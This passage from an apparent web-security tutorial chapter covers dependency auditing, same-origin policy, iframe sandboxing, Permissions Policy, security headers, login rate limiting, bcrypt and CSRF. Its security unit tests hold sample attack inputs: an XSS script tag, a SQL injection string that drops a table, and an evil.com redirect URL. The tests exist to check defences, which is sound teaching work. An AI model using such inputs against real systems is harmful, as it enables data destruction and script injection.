// Environment variable management
// Use a secrets manager, not environment variables for production
// For development, use .env files (not committed to git)
require('dotenv').config();

// Validate required environment variables
function validateEnv() {
  const required = ['JWT_SECRET', 'DATABASE_URL', 'API_KEY'];
  for (const key of required) {
    if (!process.env[key]) {
      throw new Error(`Missing required environment variable: ${key}`);
    }
  }
}
```

### 34.6.6 Dependency Auditing

```javascript
// Check for known vulnerabilities in dependencies

// npm audit
// npm audit fix
// npm audit fix --force

// Using npm-check-updates
// npx npm-check-updates -u

// Package.json scripts
{
  "scripts": {
    "audit": "npm audit",
    "audit:fix": "npm audit fix",
    "check-deps": "npx npm-check-updates",
    "security-check": "npx snyk test"
  }
}

// Automated dependency updates with Dependabot
// .github/dependabot.yml
/*
version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule:
      interval: "weekly"
    open-pull-requests-limit: 10
*/

// Using Snyk for continuous monitoring
// npm install -g snyk
// snyk auth
// snyk test
// snyk monitor

// Lockfile integrity
// Always commit package-lock.json or yarn.lock
// Verify lockfile in CI/CD:
// npm ci (clean install from lockfile)
// npm ci --ignore-scripts (skip lifecycle scripts for security)
```

---

## 34.7 Browser Security Features

### 34.7.1 Same-Origin Policy

```javascript
// Same-origin policy is the foundation of browser security
// Two URLs have the same origin if protocol, port, and hostname match

// https://example.com:443/page
// Same origin:  https://example.com:443/other
// Different:     http://example.com/page       (different protocol)
// Different:     https://example.com:8080/page (different port)
// Different:     https://other.com/page        (different host)

// What same-origin policy controls:
// - DOM access (iframe.contentDocument)
// - AJAX/XHR requests
// - Cookie access
// - Web Storage access

// Cross-origin DOM access (blocked)
const iframe = document.getElementById('cross-origin-iframe');
try {
  const doc = iframe.contentDocument; // Blocked by SOP
} catch (e) {
  console.error('Cannot access cross-origin iframe');
}

// Cross-origin AJAX (requires CORS)
fetch('https://api.other.com/data', {
  credentials: 'include', // Include cookies
}).then(response => {
  // Only succeeds if server sends proper CORS headers
});

// window.postMessage for cross-origin iframe communication
// Parent window
const iframe = document.getElementById('my-iframe');
iframe.contentWindow.postMessage('Hello', 'https://iframe-origin.com');

// Inside iframe
window.addEventListener('message', (event) => {
  // Always verify the origin
  if (event.origin !== 'https://parent-origin.com') return;

  console.log('Received:', event.data);

  // Always validate message data
  if (event.data.type === 'update') {
    // Handle update
  }
});
```

### 34.7.2 Sandboxing

```javascript
// iframe sandbox attribute restricts what an iframe can do
// <iframe src="https://untrusted.com" sandbox="allow-scripts"></iframe>

// Sandbox tokens
// allow-forms         - Allow form submission
// allow-modals        - Allow dialogs (alert, prompt, confirm)
// allow-popups        - Allow window.open
// allow-scripts       - Allow JavaScript execution
// allow-same-origin   - Allow same-origin access
// allow-top-navigation - Allow navigation of top-level window

// Restrictive sandbox (most secure)
// <iframe src="untrusted.html" sandbox></iframe>
// No scripts, forms, popups, or navigation

// Allow scripts but nothing else
// <iframe src="untrusted.html" sandbox="allow-scripts"></iframe>

// Programmatic sandbox enforcement
function createSandboxedIframe(src) {
  const iframe = document.createElement('iframe');
  iframe.src = src;
  iframe.sandbox = 'allow-scripts'; // Minimal permissions
  iframe.style.width = '100%';
  iframe.style.height = '400px';
  iframe.style.border = 'none';
  document.getElementById('container').appendChild(iframe);
  return iframe;
}

// CSP frame-src directive controls which frames can be loaded
// "frame-src https://trusted-embeds.com"
```

### 34.7.3 Feature Policy / Permissions Policy

```javascript
// Feature Policy controls which browser features a page can use
// Now called Permissions Policy

// Via HTTP header
res.setHeader(
  'Permissions-Policy',
  [
    'camera=()',
    'microphone=()',
    'geolocation=(self)',
    'payment=(self https://payments.example.com)',
    'fullscreen=(self)',
    'autoplay=(self)',
    'accelerometer=()',
    'gyroscope=()',
    'magnetometer=()',
  ].join(', ')
);

// Via iframe
// <iframe src="untrusted.com" allow="camera; microphone"></iframe>

// JavaScript API
async function requestCamera() {
  if (!navigator.permissions) {
    // Fallback: just try to use the feature
    return await navigator.mediaDevices.getUserMedia({ video: true });
  }

  const result = await navigator.permissions.query({ name: 'camera' });
  if (result.state === 'granted') {
    return await navigator.mediaDevices.getUserMedia({ video: true });
  } else if (result.state === 'prompt') {
    return await navigator.mediaDevices.getUserMedia({ video: true });
  } else {
    throw new Error('Camera permission denied');
  }
}
```

### 34.7.4 Permissions API

```javascript
// Permissions API provides a unified way to check feature permissions

// Check permission status
async function checkPermissions() {
  const permissions = [
    'geolocation',
    'notifications',
    'camera',
    'microphone',
    'persistent-storage',
  ];

  for (const name of permissions) {
    try {
      const status = await navigator.permissions.query({ name });
      console.log(`${name}: ${status.state}`);
      // States: 'granted', 'denied', 'prompt'

      // Listen for changes
      status.onchange = () => {
        console.log(`${name} permission changed to: ${status.state}`);
      };
    } catch (e) {
      console.log(`${name}: not supported`);
    }
  }
}

// Practical example: Feature detection with permission check
async function initCamera() {
  if (!navigator.mediaDevices) {
    console.error('Camera not supported');
    return;
  }

  try {
    const status = await navigator.permissions.query({ name: 'camera' });

    if (status.state === 'denied') {
      console.error('Camera permission denied');
      return;
    }

    const stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: 'environment' },
    });

    videoElement.srcObject = stream;
  } catch (err) {
    console.error('Camera initialization failed:', err);
  }
}
```

---

## 34.8 Security Headers

Security headers are HTTP response headers that instruct the browser to enforce security policies. They are easy to add and provide significant protection with minimal effort. The `helmet` library for Express sets most of them automatically.

**Why headers matter:** Even if your application code is secure, missing headers leave attack vectors open. Headers like HSTS force HTTPS, X-Frame-Options prevents clickjacking, and CSP blocks injected scripts. They are a defense-in-depth layer that costs almost nothing to implement.

```javascript
// Essential security headers for Express

const helmet = require('helmet');
app.use(helmet());

// Individual headers
app.use((req, res, next) => {
  // Prevent MIME type sniffing
  res.setHeader('X-Content-Type-Options', 'nosniff');

  // Prevent clickjacking
  res.setHeader('X-Frame-Options', 'DENY');

  // Enable XSS filter
  res.setHeader('X-XSS-Protection', '1; mode=block');

  // Strict Transport Security (HTTPS only)
  res.setHeader(
    'Strict-Transport-Security',
    'max-age=31536000; includeSubDomains; preload'
  );

  // Referrer policy
  res.setHeader('Referrer-Policy', 'strict-origin-when-cross-origin');

  // Permissions policy
  res.setHeader(
    'Permissions-Policy',
    'camera=(), microphone=(), geolocation=(self)'
  );

  next();
});

// Complete security headers configuration
function securityHeaders(req, res, next) {
  const headers = {
    'X-Content-Type-Options': 'nosniff',
    'X-Frame-Options': 'DENY',
    'X-XSS-Protection': '0', // Disable in favor of CSP
    'Strict-Transport-Security': 'max-age=31536000; includeSubDomains; preload',
    'Referrer-Policy': 'strict-origin-when-cross-origin',
    'Permissions-Policy': 'camera=(), microphone=(), geolocation=()',
    'Content-Security-Policy': "default-src 'self'; script-src 'self'",
    'X-Permitted-Cross-Domain-Policies': 'none',
    'Cross-Origin-Opener-Policy': 'same-origin',
    'Cross-Origin-Resource-Policy': 'same-origin',
    'Cross-Origin-Embedder-Policy': 'require-corp',
  };

  for (const [key, value] of Object.entries(headers)) {
    res.setHeader(key, value);
  }
  next();
}
```

---

## 34.9 Server-Side Security

```javascript
// Rate limiting
const rateLimit = require('express-rate-limit');

const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 5, // 5 attempts per window
  message: 'Too many login attempts',
  standardHeaders: true,
  legacyHeaders: false,
});

app.post('/login', loginLimiter, loginHandler);

// Brute force protection with account lockout
async function loginWithLockout(email, password) {
  const user = await db.findUserByEmail(email);

  if (!user) {
    // Use same error message to prevent user enumeration
    throw new Error('Invalid credentials');
  }

  if (user.lockedUntil && user.lockedUntil > Date.now()) {
    throw new Error('Account temporarily locked');
  }

  const valid = await bcrypt.compare(password, user.passwordHash);

  if (!valid) {
    const attempts = (user.failedAttempts || 0) + 1;
    const updates = { failedAttempts: attempts };

    if (attempts >= 5) {
      updates.lockedUntil = Date.now() + 15 * 60 * 1000; // 15 min lockout
    }

    await db.updateUser(user.id, updates);
    throw new Error('Invalid credentials');
  }

  // Reset failed attempts on successful login
  await db.updateUser(user.id, {
    failedAttempts: 0,
    lockedUntil: null,
  });

  return generateTokenPair(user);
}

// Password hashing with bcrypt
const bcrypt = require('bcrypt');
const SALT_ROUNDS = 12;

async function hashPassword(password) {
  return bcrypt.hash(password, SALT_ROUNDS);
}

async function verifyPassword(password, hash) {
  return bcrypt.compare(password, hash);
}

// CSRF protection
const csrf = require('csurf');
const csrfProtection = csrf({ cookie: true });

app.get('/form', csrfProtection, (req, res) => {
  res.render('form', { csrfToken: req.csrfToken() });
});

app.post('/process', csrfProtection, (req, res) => {
  // Token is automatically validated
  res.json({ success: true });
});
```

---

## 34.10 Testing for Security

```javascript
// Security testing strategies

// 1. Static analysis (SAST)
// Use ESLint security plugins
// npm install --save-dev eslint-plugin-security

// .eslintrc
{
  "plugins": ["security"],
  "extends": ["plugin:security/recommended"]
}

// 2. Dynamic analysis (DAST)
// Use OWASP ZAP or Burp Suite for automated scanning

// 3. Dependency scanning
// npm audit
// npx snyk test

// 4. Manual testing
// Test with different user roles
// Test with malformed input
// Test edge cases (very long strings, special characters)

// 5. Security-focused unit tests
describe('Security Tests', () => {
  test('sanitizes HTML input', () => {
    const input = '<script>alert("xss")</script>';
    expect(sanitizeHTML(input)).not.toContain('<script>');
  });

  test('validates email format', () => {
    expect(validateEmail('user@example.com')).toBe(true);
    expect(validateEmail('user@example')).toBe(false);
    expect(validateEmail('<script>@example.com')).toBe(false);
  });

  test('prevents SQL injection', async () => {
    const input = "'; DROP TABLE users; --";
    const user = await findUser(input);
    expect(user).toBeNull();
  });

  test('rejects open redirect URLs', () => {
    expect(sanitizeRedirect('https://evil.com', 'https://mysite.com')).toBeNull();
    expect(sanitizeRedirect('/dashboard', 'https://mysite.com')).toBe('/dashboard');
  });
});
```

---

## Summary

Security is not a feature you add at the end — it must be considered from the beginning of every project. Regularly audit your dependencies, test for vulnerabilities, and stay informed about new attack vectors.

| Security Area | Key Practices |
|---|---|
| XSS Prevention | Sanitize input, encode output, use CSP, DOMPurify, Trusted Types |
| Authentication | Use HttpOnly cookies, short-lived JWTs, refresh token rotation |
| CORS | Whitelist origins, handle preflight, avoid wildcard with credentials |
| CSP | Restrict script/style sources, use nonces, enable report-only mode |
| Secure Coding | Validate input, use parameterized queries, prevent prototype pollution |
| Browser Security | Respect same-origin policy, sandbox iframes, use Permissions API |
| Headers | Use helmet, enable HSTS, set proper CSP and Referrer-Policy |
| Dependencies | Audit regularly, use lockfiles, monitor with Snyk/Dependabot |

**The defense-in-depth principle:** No single security measure is sufficient. You need input validation AND output encoding AND CSP AND security headers AND proper authentication. Each layer catches what the others miss. Think of it as Swiss cheese defense — each slice has holes, but stacked together they block every attack.
